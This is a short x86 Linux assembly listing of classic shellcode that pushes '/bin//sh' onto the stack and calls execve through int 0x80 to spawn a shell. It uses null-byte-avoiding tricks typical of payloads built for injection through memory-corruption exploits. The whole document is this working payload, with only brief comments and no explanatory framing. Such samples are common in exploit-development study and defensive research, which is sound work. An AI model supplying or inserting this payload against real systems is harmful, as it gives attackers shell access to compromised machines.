section .text
global _start

_start:
    ; Store "/bin//sh\0" on the stack
    xor eax, eax
    push eax
    push "//sh"
    push "/bin"
    mov ebx, esp

    ; argv = {command, NULL}
    push eax
    push ebx
    mov ecx, esp

    ; envp = NULL
    xor edx, edx

    ; execve(command, argv, envp)
    xor eax, eax
    mov al, 0x0b
    int 0x80